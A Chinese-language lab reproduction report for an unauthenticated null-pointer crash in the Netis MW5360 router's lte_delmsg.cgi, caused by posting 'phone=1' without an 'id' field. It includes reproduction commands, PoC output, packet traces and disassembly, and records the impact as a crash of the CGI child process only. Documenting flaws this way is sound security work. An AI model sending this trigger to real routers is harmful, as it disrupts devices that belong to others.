# VULN-mw5360-90-nullderef-ltedelmsg —— Netis MW5360 V1.0.1.7563 lte_delmsg.cgi 缺 id 字段即空指针解引用崩溃（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE），`IGD_CGI_FUN_MAP` 第 12 项 `lte_delmsg.cgi` → handler `lte_delmsg`（0x41d82c，flags=0x2，免登录）
- 类型：CWE-476 空指针解引用 —— handler 读 4 个表单字段 `id`/`uid`/`total_uid`/`phone`，
  只检查“四个里至少有一个非空”，随后在 `id` 仍为 `NULL`（请求里没有 `id` 字段）时直接
  `atoi($fp+0x20)`（调用点 0x41d92c），`get_form_value` 缺失字段返回 `NULL`
- 触发：未认证 `POST /cgi-bin/lte_delmsg.cgi`，body `phone=1`（`phone` 存在、`id` 缺失）
- 可观察现象（对照 → 触发）：
  - 对照 1：`POST lte_delmsg.cgi foo=1`（四个字段全缺）→ HTTP 200 `["2"]`，boa.log 无崩溃行
  - 对照 2：`POST lte_delmsg.cgi id=1`（`id` 存在）→ 3 秒客户端超时，无 segv 行
    （handler 越过 atoi 后阻塞在 `lte_putAtCmdQueue`，lab 镜像没有运行 AT 队列属主 NetisDaemon）
  - 触发：`POST lte_delmsg.cgi phone=1` → HTTP 200 **空 body**（CGI 子进程在写响应前已死），
    `/var/log/boa.log` 新增 `./lte_delmsg.cgi(segv_handler+0x40)[0x4071d0]`（segv 行 0 → 1）；
    `GET /login.html` 仍 200（boa 自身存活）
- 证据（本目录）：
  - `evidence/VULN-mw5360-90-nullderef-ltedelmsg.pcap` —— 80 帧真实抓包，sha256
    `74a29fbff2fb91e31eea7c73a777cbf7e0210e4071de930a145afeb2ab5ab0d8`
  - `poc/vuln-mw5360-90-nullderef-ltedelmsg.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证、单请求、稳定 SIGSEGV 打掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（只计稳定崩溃的 A:H；空指针解引用未体现可控写，不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`，触发前用 `skk_get.cgi` 的 `routerState` 确认
  `login_flag=0`（未登录态）。`lte_delmsg.cgi` 在 `IGD_CGI_FUN_MAP` 里 flags=0x2（免登录位）。
- 不需要非默认配置：容器出厂 MIB 即可（不需要改 MIB、不需要先登录、不需要任何前置写操作）。
- 哪一层被卡住：`get_form_value`（0x407728）在参数链表里找不到字段时返回 `NULL`；
  `lte_delmsg` 在 0x41d8c0–0x41d908 只做了 “四个指针全为 NULL 就报错返回” 的粗检查；
  当 `phone`（或 `uid`/`total_uid`）非空而 `id` 为空时进入 0x41d928 `lw $a0, 0x20($fp)`
  （`a0=NULL`）→ 0x41d92c `jal atoi`（0x42a450），MIPS 上读地址 0 → SIGSEGV →
  二进制自带的 `segv_handler`（0x4071d0）写一行
  `./lte_delmsg.cgi(segv_handler+0x40)[0x4071d0]` 到 `/var/log/boa.log`，CGI 子进程退出，
  boa 继续服务。
- 与已交付条目的关系：`lte_delmsg.cgi`（handler `lte_delmsg` 0x41d82c）此前没有被任何已登记条目
  覆盖（已登记的 LTE 条目是 `lte_sendmsg.cgi` 的 sscanf 栈溢出 VULN-31；已登记的空指针条目
  是 `login_app.cgi` VULN-39、`skk_survey.cgi` VULN-40、`skk_set.cgi` 的 ipv6 字段 VULN-46）。
  本条是 `lte_delmsg` 自己的缺参路径：**空指针解引用**，不是缓冲区溢出、不依赖长输入。
- 未验证：真实设备；`uid`/`total_uid` 单独存在时是否同样触发（静态上同样走 atoi(NULL)，
  本轮只实测了 `phone`）；RCE（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现，tag `:1.0.1.7563`；镜像命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器启动：`docker run -itdP --name mw5360_w7e4 netis-mw5360:1.0.1.7563`（镜像名按 `docker images`
  自发现，tag `:1.0.1.7563`），`docker port mw5360_w7e4 80/tcp` 得宿主端口 56654
- 容器内观测（lab 特有）：`docker exec mw5360_w7e4 /hostbin/busybox sh -c "cat /var/log/boa.log"`
  读取崩溃行（qemu 的 stderr 也写在同一文件）。真实设备上对应的是进程/内核崩溃日志。
  PoC 通过 `docker ps` 按端口反查容器名，属于 lab 辅助步。

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起全新容器（基线要求：boa.log 无 segv_handler 行）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_w7e4 "$IMG"
PORT=$(docker port mw5360_w7e4 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200

# 2) 手动跑 PoC
python3 poc/vuln-mw5360-90-nullderef-ltedelmsg.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（另一个全新容器）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-90-nullderef-ltedelmsg.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-90-nullderef-ltedelmsg \
    --iface lo0 --capture-port $PORT2 --max-secs 30 --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-90-nullderef-ltedelmsg.pcap`，80 帧，sha256
  `74a29fbff2fb91e31eea7c73a777cbf7e0210e4071de930a145afeb2ab5ab0d8`
- 本次运行 nonce：`RV-b7d3379cf4f6a0ffed081a71`（5 个请求都带 `X-Repro-Nonce` 头，
  PCAP 原始字节里可检索到 5 次，repro-verify 已校验）
- 逐流摘要（`tshark -d tcp.port==56654,http -Y http`，帧号 / 相对时间）：
  - frame 5 t=0.00: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState`
    → frame 25 t=0.29: 200（`login_flag`:`0`，未登录）
  - frame 35 t=0.32: `POST /cgi-bin/lte_delmsg.cgi`（对照 1，Content-Length 5：`foo=1`）
    → frame 39 t=0.41: 200，body `["2"]`
  - frame 48 t=0.60: `POST /cgi-bin/lte_delmsg.cgi`（对照 2，Content-Length 4：`id=1`）
    → 无响应（handler 阻塞在 `lte_putAtCmdQueue`，客户端 3s 超时；未产生 segv 行）
  - frame 61 t=4.00: `POST /cgi-bin/lte_delmsg.cgi`（触发，Content-Length 7：`phone=1`）
    → frame 64 t=4.09: 200，body **为空**
  - frame 73 t=4.27: `GET /login.html` → frame 75 t=4.28: 200（5107 字节，boa 仍活着）
  - 全部从 127.0.0.1 临时端口发往 127.0.0.1:56654

### 5.2 关键响应 / 日志

PoC 在本条抓包 run 上的输出（同 nonce）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_lines=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie): HTTP 200 login_flag=0
[PASS] control: POST lte_delmsg.cgi foo=1 (no recognised field) -> ["2"], no segv: HTTP 200 body='["2"]' segv_lines=0
[PASS] control: POST lte_delmsg.cgi id=1 (id present) -> no segv within 3s (handler blocks later in lte_putAtCmdQueue): client=0 body='<request failed: timed out>' segv_lines=0
trigger POST /cgi-bin/lte_delmsg.cgi phone=1 -> HTTP 200 body='' new_segv=['./lte_delmsg.cgi(segv_handler+0x40)[0x4071d0]']
[PASS] trigger: POST lte_delmsg.cgi phone=1 (id absent) returns HTTP 200 empty body: HTTP 200 body=''
[PASS] trigger: boa.log gains one ./lte_delmsg.cgi(segv_handler+0x40)[0x4071d0] line: segv_lines 0->1 new=['./lte_delmsg.cgi(segv_handler+0x40)[0x4071d0]']
[PASS] after: /login.html still answers 200 (boa alive): HTTP 200
```

### 5.3 静态依据（netis.cgi.mips）

- `IGD_CGI_FUN_MAP` 0x43a8c0 第 12 项：`lte_delmsg.cgi`（串 0x425630）→ 0x41d82c，flags=2（免登录）。
- `lte_delmsg`（0x41d82c）：
  - 0x41d860–0x41d8bc：`get_form_value(params, X)` 四次，字段名串分别是
    `id`（0x428e80）、`uid`（0x428e84）、`total_uid`（0x428e88）、`phone`（0x428e94），
    结果存 `$fp+0x20/0x24/0x28/0x34`；
  - 0x41d8c0–0x41d908：依次判 `bnez` 这四个指针——**只要有一个非空就跳 0x41d910 继续**；
    四个全空才走 `printf("[\"%d\"]", 2)`（0x428b88）→ `["2"]` 并返回；
  - 0x41d910–0x41d924：`memset($fp+0x38, 0, 0x80)`；
  - 0x41d928：`lw $a0, 0x20($fp)`（= `id`，此时可为 `NULL`）；
    0x41d92c：`jal 0x42a450`（`atoi`）——`atoi(NULL)` 读地址 0 → SIGSEGV；
  - 后续（仅当 `id` 非空才可达）：0x41d94c `sprintf($fp+0x38, "AT+CMGD=%d", atoi(id))`
    （0x428e9c）→ 0x41d978 `lte_putAtCmdQueue`（lab 里无 NetisDaemon 消费，会阻塞，故对照 2 超时）。
- `get_form_value`（0x407728）缺失字段返回 `NULL`——同一套判断在其它 handler 里都有逐字段判空
  （如 `lte_sendDraftMsg` 0x41dee0 先判 `id`；`lte_sendmsg` 0x41e120 先判 phone+msg），
  `lte_delmsg` 只做了“全空”检查而漏了对 `id` 的单字段判空。
- `segv_handler` 的落盘格式 `./<argv0>(segv_handler+0x40)[0x4071d0]` 直接出现在 boa.log。

### 5.4 MANIFEST 登记

`repro-verify.sh ... --update-manifest` 写入：verdict=PASS、pcap 帧数 80、pcap_sha256
`74a29fbff2fb91e31eea7c73a777cbf7e0210e4071de930a145afeb2ab5ab0d8`、
nonce `RV-b7d3379cf4f6a0ffed081a71`、verified_at 由脚本生成。

## 6. 对照表

| # | 请求 | 参数 | HTTP | body | boa.log segv 行 |
|---|---|---|---|---|---|
| 1 | GET skk_get.cgi?app=routerState | 无 Cookie | 200 | login_flag=0 | 0 |
| 2 | POST lte_delmsg.cgi | `foo=1`（四个识别字段全缺） | 200 | `["2"]` | 0 |
| 3 | POST lte_delmsg.cgi | `id=1`（id 存在） | 无响应（3s 超时） | — | 0 |
| 4 | POST lte_delmsg.cgi | `phone=1`（phone 存在、id 缺失） | 200 | 空 | **+1** `./lte_delmsg.cgi(segv_handler+0x40)[0x4071d0]` |
| 5 | GET login.html | — | 200 | 5107 字节 | 不变（boa 存活） |

## 7. 没测的部分

- 没在真实设备上验证；`/var/log/boa.log` 的观测依赖 lab 镜像的 `docker exec`。
- 没有尝试把空指针解引用转成可控写/代码执行：`atoi(NULL)` 的读地址固定为 0，
  不提供可控内存访问，不声称 RCE。
- 只实测了 `phone` 单独存在时的触发形状；`uid` / `total_uid` 单独存在的路径按静态分析同样
  落到 0x41d92c 的 atoi(NULL)，未单独抓包。
- 对照 2（`id=1`）在 lab 中会阻塞在 `lte_putAtCmdQueue`（AT 队列属主 NetisDaemon 不在镜像
  里运行），因此以 3 秒客户端超时 + 无 segv 行作为“id 存在不崩溃”的对照；PoC 之后用 docker
  exec 杀掉该阻塞子进程。真实设备上该调用由 NetisDaemon 消费，不阻塞。
- 没有测试同一 handler 在 `id` 非数字字符串（如 `id=abc`）时的更深路径（先 atoi→0，再走
  AT 队列；lab 下会阻塞，同样不可达下一步）。
